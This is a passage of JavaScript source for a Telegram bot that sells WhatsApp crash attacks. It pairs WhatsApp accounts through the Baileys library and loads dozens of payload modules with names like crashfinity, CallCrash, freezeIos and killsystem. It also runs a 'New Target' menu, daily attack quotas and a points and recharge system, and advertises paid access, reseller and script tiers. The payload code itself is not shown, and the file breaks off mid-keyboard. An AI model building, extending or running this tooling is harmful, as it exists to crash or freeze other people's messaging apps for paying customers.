process.env.NTBA_FIX_350 = 1;
const { Bot, InlineKeyboard, GrammyError, HttpError } = require('grammy');
const fs = require('fs');
const path = require('path');
const config = require('./config');
const { default: makeWASocket, useMultiFileAuthState, delay, DisconnectReason, makeCacheableSignalKeyStore } = require('@whiskeysockets/baileys');
const pino = require('pino');

console.clear();

const DEVELOPER = {
    name: '𝘋𝘳. 𝘢𝘩𝘮𝘦𝘥',
    username: '@M0_3MK',
    full: '𝘋𝘳. 𝘢𝘩𝘮𝘦𝘥 | @M0_3MK'
};


const CE = {
    settings: '<tg-emoji emoji-id="5874962223759103487">⚙️</tg-emoji>',
    folder: '<tg-emoji emoji-id="5298853345241358103">🗂</tg-emoji>',
    megaphone: '<tg-emoji emoji-id="5298609030321691620">📣</tg-emoji>',
    chart: '<tg-emoji emoji-id="5967336795518540935">📊</tg-emoji>',
    people: '<tg-emoji emoji-id="6032609071373226027">👥</tg-emoji>',
    writing: '<tg-emoji emoji-id="5197269100878907942">✍️</tg-emoji>',
    memo: '<tg-emoji emoji-id="6323391830624831229">📝</tg-emoji>',
    tools: '<tg-emoji emoji-id="5215376811847858237">🛠</tg-emoji>',
    ticket: '<tg-emoji emoji-id="5418010521309815154">🎫</tg-emoji>',
    redCircle: '<tg-emoji emoji-id="5965343488311563294">🔴</tg-emoji>',
    fire: '<tg-emoji emoji-id="5960914406366779993">🔥</tg-emoji>',
    globe: '<tg-emoji emoji-id="4956560549287560231">🌐</tg-emoji>',
    wizard: '<tg-emoji emoji-id="5298907998700189550">🧙‍♀️</tg-emoji>',
    satellite: '<tg-emoji emoji-id="5388704211397522006">📡</tg-emoji>',
    sparkles: '<tg-emoji emoji-id="4956436416142771580">✨</tg-emoji>',
    diamond: '<tg-emoji emoji-id="5283139309740765379">💎</tg-emoji>',
    lock: '<tg-emoji emoji-id="5870972873450984431">🔐</tg-emoji>',
    unlock: '<tg-emoji emoji-id="5429405838345265327">🔓</tg-emoji>',
    trophy: '<tg-emoji emoji-id="4965355499848467445">🏆</tg-emoji>',
    mute: '<tg-emoji emoji-id="6039505337151655702">🔇</tg-emoji>',
    person: '<tg-emoji emoji-id="5884366771913233289">👤</tg-emoji>',
    siren: '<tg-emoji emoji-id="5395695537687123235">🚨</tg-emoji>',
    search: '<tg-emoji emoji-id="5859316104576374393">🔍</tg-emoji>',
    link: '<tg-emoji emoji-id="5776078972659962594">🔗</tg-emoji>',
    wheat: '<tg-emoji emoji-id="5366274805551087774">🌾</tg-emoji>',
    bug: '<tg-emoji emoji-id="5314507981344220324">🐛</tg-emoji>',
    poop: '<tg-emoji emoji-id="5935973359480213803">💩</tg-emoji>',
    wolf: '<tg-emoji emoji-id="5314507981344220324">🐺</tg-emoji>',
    back: '<tg-emoji emoji-id="5352759161945867747">🔙</tg-emoji>',
    ios: '<tg-emoji emoji-id="5440584199402693616">🤍</tg-emoji>',
    android: '<tg-emoji emoji-id="6048857619848761040">👽</tg-emoji>',
};
const BUTTON_CE = {
    settings: '5874962223759103487',
    people: '6032609071373226027',
    redCircle: '5965343488311563294',
    fire: '5960914406366779993',
    globe: '4956560549287560231',
    satellite: '5388704211397522006',
    sparkles: '4956436416142771580',
    diamond: '5283139309740765379',
    search: '5859316104576374393',
    link: '5776078972659962594',
    bug: '5314507981344220324',
    poop: '5935973359480213803',
    back: '5352759161945867747',
    ios: '5440584199402693616',
    android: '6048857619848761040',
};

process.on('uncaughtException', (err) => {
    console.error('\x1b[31m[CRITICAL ERROR] Uncaught Exception:\x1b[0m', err);
});
process.on('unhandledRejection', (reason, promise) => {
    console.error('\x1b[31m[CRITICAL ERROR] Unhandled Rejection:\x1b[0m', reason);
});

const LoveDir = './Love';
if (!fs.existsSync(LoveDir)) fs.mkdirSync(LoveDir);

const activeBots = {};
const startTime = Date.now();
const LoveLogo = config.logo;
const waSessions = {};


const userStates = {}; 

function setState(userId, action, data = {}) {
    userStates[userId.toString()] = { action, data };
}

function getState(userId) {
    return userStates[userId.toString()] || null;
}

function clearState(userId) {
    delete userStates[userId.toString()];
}

const NORLoves = `./NOR/S7/`;
const CrashLogic = require(NORLoves + 'crashfinity');
const stickerLogic = require(NORLoves + 'StickerCrash');
const CallLogic = require(NORLoves + 'CallCrash');
const XLogic = require(NORLoves + 'Xdelay');
const IosLogic = require(NORLoves + 'IosInvisible');
const XgcLogic = require(NORLoves + 'Xgc');
const xbetainvisLogic = require(NORLoves + 'xbetainvis');
const testlogic = require(NORLoves + 'test');
const crashjamLogic = require(NORLoves + 'crashjam');
const killsystemLogic = require(NORLoves + 'killsystem');
const gcFrzLogic = require(NORLoves + 'gcFrz');
const SuperPayload = require(NORLoves + 'SuperPayload');
const SuperGroupBugLogic = require(NORLoves + 'SuperGroupBug');
// ===== Extended Bug Logic Modules (safe require) =====
function safeRequire(p) { try { return require(p); } catch(e) { console.log('[WARN] Missing module:', p); return null; } }
const crashOneHitxV2Logic = safeRequire(NORLoves + 'crashOneHitxV2');
const foxdelaybetaLogic = safeRequire(NORLoves + 'foxdelaybeta');
const jondelaytestLogic = safeRequire(NORLoves + 'jondelaytest');
const crashinvisibleLogic = safeRequire(NORLoves + 'crashinvisible');
const BetaDelayLogic = safeRequire(NORLoves + 'BetaDelay');
const InVisDelayLocLogic = safeRequire(NORLoves + 'InVisDelayLoc');
const ScarDelayspamLogic = safeRequire(NORLoves + 'ScarDelayspam');
const delayzanybytoyaLogic = safeRequire(NORLoves + 'delayzanybytoya');
const VnXDelayHarrdLogic = safeRequire(NORLoves + 'VnXDelayHarrd');
const nullForceLogic = safeRequire(NORLoves + 'nullForce');
const invsNewIosLogic = safeRequire(NORLoves + 'invsNewIos');
const ios26Logic = safeRequire(NORLoves + 'ios26');
const foxdelaybetabbLogic = safeRequire(NORLoves + 'foxdelaybetabb');
const foxdelaybetapLogic = safeRequire(NORLoves + 'foxdelaybetap');
const ZenoDelayNewBetaLogic = safeRequire(NORLoves + 'ZenoDelayNewBeta');
const sayRepeatLogic = safeRequire(NORLoves + 'sayRepeat');
const callCrashLogic = safeRequire(NORLoves + 'callCrash');
const crashmsgLogic = safeRequire(NORLoves + 'crashmsg');
const chatFrezz0eLogic = safeRequire(NORLoves + 'chatFrezz0e');
const iosCttLogic = safeRequire(NORLoves + 'iosCtt');
const xgc4Logic = safeRequire(NORLoves + 'xgc4');
const foxIosInviLogic = safeRequire(NORLoves + 'foxIosInvi');
const freezeIosLogic = safeRequire(NORLoves + 'freezeIos');
const forcerLogic = safeRequire(NORLoves + 'forcer');
const forcergpLogic = safeRequire(NORLoves + 'forcergp');
const IosfoxkillLogic = safeRequire(NORLoves + 'Iosfoxkill');
const xiosinvLogic = safeRequire(NORLoves + 'xiosinv');
const foxSpamIosLogic = safeRequire(NORLoves + 'foxSpamIos');
const foxDelay1Logic = safeRequire(NORLoves + 'foxDelay1');
const UitoyaLogic = safeRequire(NORLoves + 'Uitoya');
const groupInInvisLogic = safeRequire(NORLoves + 'groupInInvis');
const sendOfferCallLogic = safeRequire(NORLoves + 'sendOfferCall');
const foxBetaAILogic = safeRequire(NORLoves + 'foxBetaAI');
const foxOutBrutalLogic = safeRequire(NORLoves + 'foxOutBrutal');
const xinvikillLogic = safeRequire(NORLoves + 'xinvikill');
const protocolbug7Logic = safeRequire(NORLoves + 'protocolbug7');
const blankfox2Logic = safeRequire(NORLoves + 'blankfox2');
const invigroupLogic = safeRequire(NORLoves + 'invigroup');
const sendMessagesForDurationXLogic = safeRequire(NORLoves + 'sendMessagesForDurationX');
const sendMessagesForDurationLogic = safeRequire(NORLoves + 'sendMessagesForDuration');

const colors = {
    reset: "\x1b[0m", gray: "\x1b[90m", blue: "\x1b[34m", green: "\x1b[32m",
    red: "\x1b[31m", magenta: "\x1b[35m", cyan: "\x1b[36m", yellow: "\x1b[33m"
};

function getRuntime() {
    const now = Date.now();
    const diff = now - startTime;
    const days = Math.floor(diff / (1000 * 60 * 60 * 24));
    const hours = Math.floor((diff / (1000 * 60 * 60)) % 24);
    const minutes = Math.floor((diff / (1000 * 60)) % 60);
    return `${days}d ${hours}h ${minutes}m`;
}

function log(type, user, message) {
    const time = new Date().toLocaleTimeString();
    const timestamp = `${colors.gray}[${time}]${colors.reset}`;
    let typeTag = "";
    if (type === 'info') typeTag = `${colors.blue}INFO${colors.reset}`;
    if (type === 'success') typeTag = `${colors.green}SUCCESS${colors.reset}`;
    if (type === 'error') typeTag = `${colors.red}ERROR${colors.reset}`;
    if (type === 'command') typeTag = `${colors.magenta}CMD${colors.reset}`;
    const userTag = user ? `${colors.cyan}${user}${colors.reset}` : "SYSTEM";
    console.log(`${timestamp} | ${typeTag} | ${userTag} | ${message}`);
}


const getDB = () => {
    const dbPath = path.join(LoveDir, 'data.json');
    if (!fs.existsSync(dbPath)) return {
        tokens: [], premium: [], resellers: [], lang: {}, points: {},
        admins: [], forceSub: [], banned: [],
        prices_access: '15$', prices_resell: '30$', prices_script: '100$',
        welcomeMsg: '', botState: 'on',
        dailyAttackLimit: 3, inviteReward: 10, dailyAttacks: {}
    };
    try {
        const content = fs.readFileSync(dbPath);
        const parsed = JSON.parse(content);
        if (Array.isArray(parsed)) return {
            tokens: parsed, premium: [], resellers: [], lang: {}, points: {},
            admins: [], forceSub: [], banned: [],
            prices_access: '15$', prices_resell: '30$', prices_script: '100$',
            welcomeMsg: '', botState: 'on'
        };
        return {
            state: typeof parsed.state === 'number' ? parsed.state : 0,
            tokens: parsed.tokens || [],
            premium: parsed.premium || [],
            resellers: parsed.resellers || [],
            lang: parsed.lang || {},
            points: parsed.points || {},
            admins: parsed.admins || [],
            forceSub: parsed.forceSub || [],
            banned: parsed.banned || [],
            prices_access: parsed.prices_access || '15$',
            prices_resell: parsed.prices_resell || '30$',
            prices_script: parsed.prices_script || '100$',
            welcomeMsg: parsed.welcomeMsg || '',
            botState: parsed.botState || 'on',
            dailyAttackLimit: parsed.dailyAttackLimit !== undefined ? parsed.dailyAttackLimit : 3,
            inviteReward: parsed.inviteReward !== undefined ? parsed.inviteReward : 10,
            dailyAttacks: parsed.dailyAttacks || {}
        };
    } catch (err) {
        log('error', null, 'Database Read Error: ' + err.message);
        return {
            tokens: [], premium: [], resellers: [], lang: {}, points: {},
            admins: [], forceSub: [], banned: [],
            prices_access: '15$', prices_resell: '30$', prices_script: '100$',
            welcomeMsg: '', botState: 'on'
        };
    }
};

const saveDB = (data) => {
    try {
        fs.writeFileSync(path.join(LoveDir, 'data.json'), JSON.stringify(data, null, 2));
    } catch (err) {
        log('error', null, 'Database Save Error: ' + err.message);
    }
};


function isAdmin(userId) {
    const db = getDB();
    const id = userId.toString();
    return id === config.adminId.toString() || (db.admins || []).includes(id);
}


function isBanned(userId) {
    const db = getDB();
    return (db.banned || []).includes(userId.toString());
}

function isPremiumUser(userId) {
    const db = getDB();
    const id = userId.toString();
    return db.premium.includes(id) || db.resellers.includes(id) || id === config.adminId.toString();
}

function getTodayKey() {
    const now = new Date();
    return `${now.getFullYear()}-${String(now.getMonth() + 1).padStart(2, '0')}-${String(now.getDate()).padStart(2, '0')}`;
}

function getDailyAttackCount(userId) {
    const db = getDB();
    const id = userId.toString();
    const today = getTodayKey();
    const dailyAttacks = db.dailyAttacks || {};
    if (!dailyAttacks[today]) return 0;
    return dailyAttacks[today][id] || 0;
}

function incrementDailyAttack(userId) {
    const db = getDB();
    const id = userId.toString();
    const today = getTodayKey();
    if (!db.dailyAttacks) db.dailyAttacks = {};
    if (!db.dailyAttacks[today]) db.dailyAttacks[today] = {};
    db.dailyAttacks[today][id] = (db.dailyAttacks[today][id] || 0) + 1;
    // Clean old days (keep only today)
    for (const key of Object.keys(db.dailyAttacks)) {
        if (key !== today) delete db.dailyAttacks[key];
    }
    saveDB(db);
}

function canUserAttack(userId) {
    if (isPremiumUser(userId)) return { allowed: true, remaining: Infinity, limit: Infinity };
    const db = getDB();
    const limit = db.dailyAttackLimit !== undefined ? db.dailyAttackLimit : 3;
    const used = getDailyAttackCount(userId);
    if (used >= limit) return { allowed: false, remaining: 0, limit };
    return { allowed: true, remaining: limit - used, limit };
}

function getInviteReward() {
    const db = getDB();
    return db.inviteReward !== undefined ? db.inviteReward : 10;
}



function getUserPoints(userId) {
    const db = getDB();
    const id = userId.toString();
    if (db.premium.includes(id) || db.resellers.includes(id) || id === config.adminId.toString()) return Infinity;
    return db.points[id] !== undefined ? db.points[id] : 100;
}

function addUserPoints(userId, points) {
    const db = getDB();
    if (!db.points) db.points = {};
    const id = userId.toString();
    db.points[id] = (db.points[id] !== undefined ? db.points[id] : 100) + points;
    saveDB(db);
}

function setUserPoints(userId, points) {
    const db = getDB();
    if (!db.points) db.points = {};
    db.points[userId.toString()] = points;
    saveDB(db);
}

function sendNORLove(bot, chatId) {
    bot.api.sendMessage(
        chatId,
        `🚫 <b>You are not authorized to use this command.</b>\n\n` +
        `📩 Please contact the developer: ${DEVELOPER.full}\n\n` +
        `💰 <b>Price/Cost:</b>\n` +
        `✅ <b>Permanent Access</b>: 15$\n` +
        `✅ <b>Permanent Resell</b>: 30$\n` +
        `✅ <b>Script (No Encryption, 100%)</b>: 100$`,
        { parse_mode: 'HTML' }
    );
}

function LoveGlobalState(userId) {
    return true;
}

function GetSessionForUser(userId, chatId) {
    let db = getDB();
    const isPremium = (
        userId.toString() === config.adminId.toString() ||
        db.resellers.includes(userId.toString()) ||
        db.premium.includes(userId.toString()) ||
        (db.admins || []).includes(userId.toString())
    );

    let eligibleSessions = [];

    if (isPremium) {
        Object.values(waSessions).forEach(sessions => {
            if (Array.isArray(sessions)) {
                sessions.forEach(s => eligibleSessions.push(s));
            }
        });
        if (eligibleSessions.length === 0) {
            return { error: '❌ No numbers connected in the system globally.' };
        }
        return eligibleSessions[Math.floor(Math.random() * eligibleSessions.length)];
    } else {
        if (!waSessions[chatId] || waSessions[chatId].length === 0) {
            return { error: '❌ No Number connected please use the pair button to connect' };
        }
        return waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
    }
}


async function StartLovingNOR(chatId, number, NOR) {
    const authPath = `./Love/auth/${chatId}/${number}`;
    const isNewLogin = !fs.existsSync(path.join(authPath, 'creds.json'));

    if (!fs.existsSync(authPath)) {
        fs.mkdirSync(authPath, { recursive: true });
    }

    const { state, saveCreds } = await useMultiFileAuthState(authPath);

    const NORxS7 = makeWASocket({
        logger: pino({ level: 'silent' }),
        printQRInTerminal: false,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: "fatal" }).child({ level: "fatal" })),
        },
        browser: ['Mac OS', 'Safari', '10.15.7'],
        markOnlineOnConnect: true
    });

    if (!NORxS7.authState.creds.registered) {
        await delay(1500);
        try {
            const code = await NORxS7.requestPairingCode(number, `AHMEDASD`);
            NOR.api.sendMessage(chatId, `╭──────「 𝗣𝗮𝗶𝗿𝗶𝗻𝗴 𝗖𝗼𝗱𝗲 」──────╮\n│➻ Nᴜᴍʙᴇʀ : ${number}\n│➻ Pᴀɪʀɪɴɢ ᴄᴏᴅᴇ : <code>${code?.match(/.{1,4}/g)?.join("-") || code}</code>\n╰───────────────────────╯`, { parse_mode: 'HTML' });
        } catch (err) {
            log('error', 'WhatsApp', `Error requesting code: ${err.message}`);
        }
    }

    NORxS7.ev.on('creds.update', saveCreds);

    NORxS7.ev.on("connection.update", async (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'connecting') {
            log('info', 'WhatsApp', `Connecting: ${number}`);
        }

        if (connection === "open") {
            log('success', 'WhatsApp', `Connected: ${number}`);
            if (!waSessions[chatId]) waSessions[chatId] = [];
            waSessions[chatId].push({ sock: NORxS7, num: number });
            if (isNewLogin) {
                await NOR.api.sendMessage(chatId, `✅ <b>WhatsApp Connected!</b>\nNumber: ${number}.`, { parse_mode: 'HTML' }).catch(() => {});
            }
        }
        if (connection === "close") {
            if (waSessions[chatId]) {
                waSessions[chatId] = waSessions[chatId].filter(s => s.num !== number);
            }

            let reason = lastDisconnect?.error?.output?.statusCode;
            log('error', 'WhatsApp', `Connection closed for ${number}. Reason: ${reason}`);
            if (reason === DisconnectReason.restartRequired || reason === DisconnectReason.connectionLost) {
                log('info', 'WhatsApp', `Restarting/Reconnecting session for ${number}...`);
                StartLovingNOR(chatId, number, NOR);
            } else if (reason === DisconnectReason.loggedOut || reason === 401) {
                log('error', 'WhatsApp', `Session for ${number} is permanently LOGGED OUT.`);
                await NOR.api.sendMessage(chatId, `❌ <b>WhatsApp Logged Out</b>\nNumber: ${number}\nSession has been terminated. Please pair again.`, { parse_mode: 'HTML' }).catch(() => {});
                const NORPaTH = `./Love/auth/${chatId}/${number}`;
                if (fs.existsSync(NORPaTH)) fs.rmSync(NORPaTH, { recursive: true, force: true });
            } else if (reason === DisconnectReason.timedOut) {
                log('error', 'WhatsApp', `Timed out for ${number}. Reconnecting...`);
                StartLovingNOR(chatId, number, NOR);
            } else {
                await NOR.api.sendMessage(chatId, `⚠️ <b>Connection Closed</b>\nNumber: ${number}\nReason: ${reason}`, { parse_mode: 'HTML' }).catch(() => {});
            }
        }
    });
}

async function AutoLovingWithNOR(NOR) {
    const NORBase = './Love/auth';
    if (!fs.existsSync(NORBase)) return;
    try {
        const chatIds = fs.readdirSync(NORBase);
        for (const chatId of chatIds) {
            const chatPath = path.join(NORBase, chatId);
            if (!fs.statSync(chatPath).isDirectory()) continue;
            const numbers = fs.readdirSync(chatPath);
            for (const number of numbers) {
                const sessionPath = path.join(chatPath, number);
                if (fs.existsSync(path.join(sessionPath, 'creds.json'))) {
                    log('info', 'SYSTEM', `Found saved session for ${number}, Reconnecting...`);
                    await new Promise(resolve => setTimeout(resolve, 3000));
                    StartLovingNOR(chatId, number, NOR);
                }
            }
        }
    } catch (err) {
        log('error', 'SYSTEM', `AutoReconnect Error: ${err.message}`);
    }
}

async function NORNaverdead(token, errorMsg) {
    let db = getDB();
    const tokenObj = db.tokens.find(t => t.token === token);
    if (!tokenObj) return;

    const ownerId = tokenObj.owner;
    try {
        const mainBot = activeBots[config.mainToken];
        if (mainBot) {
            await mainBot.api.sendMessage(
                ownerId,
                `❌ <b>Token Error</b>\n\nYour bot token is not working.\nReason: <code>${errorMsg}</code>\n\nToken has been removed automatically.`,
                { parse_mode: 'HTML' }
            );
        }
    } catch (e) {
        log('error', 'SYSTEM', 'Failed to notify token owner');
    }

    db.tokens = db.tokens.filter(t => t.token !== token);
    saveDB(db);

    if (activeBots[token]) {
        try { await activeBots[token].stop(); } catch {}
        delete activeBots[token];
    }

    log('info', 'SYSTEM', `Dead token auto-removed: ${token.substring(0, 10)}...`);
}

function GetNORLove(love) {
    const db = getDB();
    if (love.toString() === config.adminId.toString()) return 'Owner';
    if (db.resellers.includes(love.toString())) return 'Reseller';
    if (db.premium.includes(love.toString())) return 'Premium';
    if ((db.admins || []).includes(love.toString())) return 'Admin';
    return 'Free User';
}

function MainNORLove(name, uptime, love, lang = 'ar') {
    const status = GetNORLove(love);
    if (lang === 'en') {
        return `┌──────┤ ${config.bot} ├──────┐\n│➻ Name: ${name}\n│➻ Status: ${status}\n│➻ Online: ${uptime}\n└──────────────────────┘`;
    }
    return `┌──────┤ ${config.bot} ├──────┐\n│➻ الاسم: ${name}\n│➻ الحالة: ${status}\n│➻ المتصلة: ${uptime}\n└──────────────────────┘`;
}

function BvgNORLove(cleanTarget, lang = 'ar') {
    if (lang === 'en') {
        return `┏━━━━━━〣 𝗡𝗢𝗧𝗜𝗙𝗜𝗖𝗔𝗧𝗜𝗢𝗡 〣━━━━━━━┓\n┃ ᴘʟᴇᴀsᴇ ᴡᴀɪᴛ...\n┃ ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ sᴇɴᴅɪɴɢ ʙᴜɢ \n┃ Tᴀʀɢᴇᴛ : ${cleanTarget}\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━┛`;
    }
    return `┏━━━━━━〣 𝗡𝗢𝗧𝗜𝗙𝗜𝗖𝗔𝗧𝗜𝗢𝗡 〣━━━━━━━┓\n┃ الرجاء الانتظار...\n┃ البوت يقوم بإرسال الكراش \n┃ الهدف : ${cleanTarget}\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━┛`;
}


async function editOrReply(ctx, text, options = {}) {
    const opts = { parse_mode: 'HTML', ...options };
    try {
        // Delete the old message first
        try { await ctx.deleteMessage(); } catch (e) { /* message may be too old or already deleted */ }
    } catch (e) {}
    // Send a new message via raw API to bypass grammY's HTML parser
    // (grammY's parser doesn't recognize <tg-emoji> tags in older versions)
    try {
        const chatId = ctx.chat.id;
        if (LoveLogo) {
            return await ctx.api.raw.sendPhoto({
                chat_id: chatId,
                photo: LoveLogo,
                caption: text,
                parse_mode: 'HTML',
                ...(opts.reply_markup ? { reply_markup: opts.reply_markup } : {})
            });
        } else {
            return await ctx.api.raw.sendMessage({
                chat_id: chatId,
                text: text,
                parse_mode: 'HTML',
                ...(opts.reply_markup ? { reply_markup: opts.reply_markup } : {})
            });
        }
    } catch (e) {
        // Fallback: try without tg-emoji tags
        try {
            const cleanText = text.replace(/<tg-emoji[^>]*>/g, '').replace(/<\/tg-emoji>/g, '');
            const chatId = ctx.chat.id;
            if (LoveLogo) {
                return await ctx.api.raw.sendPhoto({
                    chat_id: chatId,
                    photo: LoveLogo,
                    caption: cleanText,
                    parse_mode: 'HTML',
                    ...(opts.reply_markup ? { reply_markup: opts.reply_markup } : {})
                });
            } else {
                return await ctx.api.raw.sendMessage({
                    chat_id: chatId,
                    text: cleanText,
                    parse_mode: 'HTML',
                    ...(opts.reply_markup ? { reply_markup: opts.reply_markup } : {})
                });
            }
        } catch (e2) {
            log('error', 'editOrReply', `All methods failed: ${e2.message}`);
        }
    }
}

async function replyWithPhotoRaw(ctx, photo, options = {}) {
    try {
        return await ctx.api.raw.sendPhoto({
            chat_id: ctx.chat.id,
            photo: photo,
            ...options
        });
    } catch (e) {
        // Fallback without tg-emoji tags
        if (options.caption) {
            options.caption = options.caption.replace(/<tg-emoji[^>]*>/g, '').replace(/<\/tg-emoji>/g, '');
        }
        try {
            return await ctx.api.raw.sendPhoto({
                chat_id: ctx.chat.id,
                photo: photo,
                ...options
            });
        } catch (e2) {
            return await ctx.reply(photo, options);
        }
    }
}


async function checkForceSub(api, userId) {
    const db = getDB();
    const channels = db.forceSub || [];
    if (channels.length === 0) return { allSubscribed: true, notSubscribed: [] };

    const notSubscribed = [];
    for (const channel of channels) {
        try {
            const member = await api.getChatMember(channel, userId);
            if (member.status === 'left' || member.status === 'kicked') {
                notSubscribed.push(channel);
            }
        } catch {
            notSubscribed.push(channel);
        }
    }
    return { allSubscribed: notSubscribed.length === 0, notSubscribed };
}

function createForceSubKeyboard(channels, lang = 'ar') {
    const rows = [];
    channels.forEach((channel, i) => {
        const cleanChannel = channel.startsWith('@') ? channel : '@' + channel;
        rows.push([{
            text: lang === 'en' ? `Join ${cleanChannel}` : `اشترك في ${cleanChannel}`,
            url: `https://t.me/${cleanChannel.replace('@', '')}`,
            style: i % 2 === 0 ? 'primary' : 'success',
            icon_custom_emoji_id: '5298609030321691620'
        }]);
    });
    rows.push([{
        text: lang === 'en' ? 'I Subscribed — Verify' : 'اشتركت — تحقق',
        callback_data: 'check_sub',
        style: 'danger'
    }]);
    return { inline_keyboard: rows };
}

function startNORLoveBot(token) {
    try {
        if (!token || typeof token !== 'string' || token.length < 10) {
            log('error', 'STARTUP', 'Invalid or missing bot token!');
            return null;
        }
        const NOR = new Bot(token);
        NOR.api.config.use(async (prev, method, payload, signal) => {
            return await prev(method, { parse_mode: 'HTML', ...payload }, signal);
        });

        

        function createMainKeyboard(userId, lang = 'ar') {
            const admin = isAdmin(userId);
            const en = lang === 'en';

            const rows = [
                [
                    {
                        text: en ? 'BUG MENU' : 'قائمة الهجمات',
                        callback_data: 'bug_menu',
                        style: 'danger',
                        icon_custom_emoji_id: BUTTON_CE.bug
                    },
                    {
                        text: en ? 'PAIR' : 'ربط الأرقام',
                        callback_data: 'pair_menu',
                        style: 'primary',
                        icon_custom_emoji_id: BUTTON_CE.poop
                    }
                ]
            ];

            if (admin) {
                rows.push([
                    {
                        text: en ? 'MISC MENU' : 'لوحة التحكم',
                        callback_data: 'admin_panel',
                        style: 'danger',
                        icon_custom_emoji_id: BUTTON_CE.settings
                    }
                ]);
            }

            rows.push([
                {
                    text: en ? 'Language' : 'اللغة',
                    callback_data: 'change_lang',
                    style: 'primary',
                    icon_custom_emoji_id: BUTTON_CE.globe
                }
            ]);

            return { inline_keyboard: rows };
        }

        function createBugMenuKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'New Target' : 'استهداف جديد', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Balance' : 'رصيدي', callback_data: 'balance', style: 'success', icon_custom_emoji_id: BUTTON_CE.diamond }
                ],
                [
                    { text: en ? 'Recharge' : 'شحن نقاط', callback_data: 'recharge', style: 'success', icon_custom_emoji_id: BUTTON_CE.sparkles },
                    { text: en ? 'Invite' : 'رابط دعوة', callback_data: 'invite', style: 'primary', icon_custom_emoji_id: BUTTON_CE.link }
                ],
                [
                    { text: en ? 'Info' : 'معلومات', callback_data: 'info', style: 'success', icon_custom_emoji_id: BUTTON_CE.search },
                    { text: '🔙', callback_data: 'back_main', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createPairMenuKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Pair New Number' : 'ربط رقم جديد', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: en ? 'My Numbers' : 'أرقامي', callback_data: 'wa_my_numbers', style: 'primary', icon_custom_emoji_id: BUTTON_CE.folder }
                ],
                [
                    { text: en ? 'Delete Number' : 'حذف رقم', callback_data: 'wa_delete_number', style: 'danger', icon_custom_emoji_id: BUTTON_CE.tools },
                    { text: '🔙', callback_data: 'back_main', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }
        function createRechargeKeyboard(lang = 'ar') {
            const styles = ['success', 'primary', 'success', 'primary'];
            const prices = lang === 'en'
                ? [['10 Stars → 50 pts', 'recharge_10'], ['25 Stars → 150 pts', 'recharge_25'], ['50 Stars → 350 pts', 'recharge_50'], ['100 Stars → 800 pts', 'recharge_100']]
                : [['10 نجوم → 50 نقطة', 'recharge_10'], ['25 نجوم → 150 نقطة', 'recharge_25'], ['50 نجوم → 350 نقطة', 'recharge_50'], ['100 نجوم → 800 نقطة', 'recharge_100']];
            const rows = prices.map((p, i) => [{ text: p[0], callback_data: p[1], style: styles[i], icon_custom_emoji_id: '4956436416142771580' }]);
            rows.push([{ text: '🔙', callback_data: 'bug_menu', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }]);
            return { inline_keyboard: rows };
        }

        function createAdminKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Broadcast' : 'برودكاست', callback_data: 'admin_broadcast', style: 'danger', icon_custom_emoji_id: '5298609030321691620' },
                    { text: en ? 'Statistics' : 'الإحصائيات', callback_data: 'admin_stats', style: 'primary', icon_custom_emoji_id: '5967336795518540935' }
                ],
                [
                    { text: en ? 'Prices' : 'الأسعار', callback_data: 'admin_prices', style: 'success', icon_custom_emoji_id: '5418010521309815154' },
                    { text: en ? 'Admins' : 'الأدمنية', callback_data: 'admin_admins', style: 'danger', icon_custom_emoji_id: '6032609071373226027' }
                ],
                [
                    { text: en ? 'Force Sub' : 'اشتراك إجباري', callback_data: 'admin_force_sub', style: 'success', icon_custom_emoji_id: '5388704211397522006' },
                    { text: en ? 'User Points' : 'إدارة النقاط', callback_data: 'admin_points', style: 'primary', icon_custom_emoji_id: '5283139309740765379' }
                ],
                [
                    { text: en ? 'Premium' : 'المميزين', callback_data: 'admin_premium', style: 'success', icon_custom_emoji_id: '5298907998700189550' },
                    { text: en ? 'Resellers' : 'التجار', callback_data: 'admin_resellers', style: 'danger', icon_custom_emoji_id: '4965355499848467445' }
                ],
                [
                    { text: en ? 'Tokens' : 'التوكنز', callback_data: 'admin_tokens', style: 'primary', icon_custom_emoji_id: '5418010521309815154' },
                    { text: en ? 'Banned' : 'المحظورين', callback_data: 'admin_banned', style: 'danger', icon_custom_emoji_id: '5870972873450984431' }
                ],
                [
                    { text: en ? 'Set Welcome' : 'رسالة ترحيب', callback_data: 'admin_welcome', style: 'success', icon_custom_emoji_id: '6323391830624831229' },
                    { text: en ? 'Bot State' : 'حالة البوت', callback_data: 'admin_botstate', style: 'primary', icon_custom_emoji_id: '5874962223759103487' }
                ],
                [
                    { text: en ? 'Daily Limit' : 'حد الهجمات', callback_data: 'admin_daily_limit', style: 'success', icon_custom_emoji_id: '5298853345241358103' },
                    { text: en ? 'Invite Reward' : 'مكافأة الدعوة', callback_data: 'admin_invite_reward', style: 'primary', icon_custom_emoji_id: '5776078972659962594' }
                ],
                [
                    { text: '🔙', callback_data: 'back_main', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createSubAdminKeyboard(callback, lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Add' : 'إضافة', callback_data: 'add_' + callback, style: 'success', icon_custom_emoji_id: '5197269100878907942' },
                    { text: en ? 'Remove' : 'إزالة', callback_data: 'remove_' + callback, style: 'danger', icon_custom_emoji_id: '5215376811847858237' }
                ],
                [
                    { text: en ? 'List' : 'القائمة', callback_data: 'list_' + callback, style: 'primary', icon_custom_emoji_id: '5298853345241358103' },
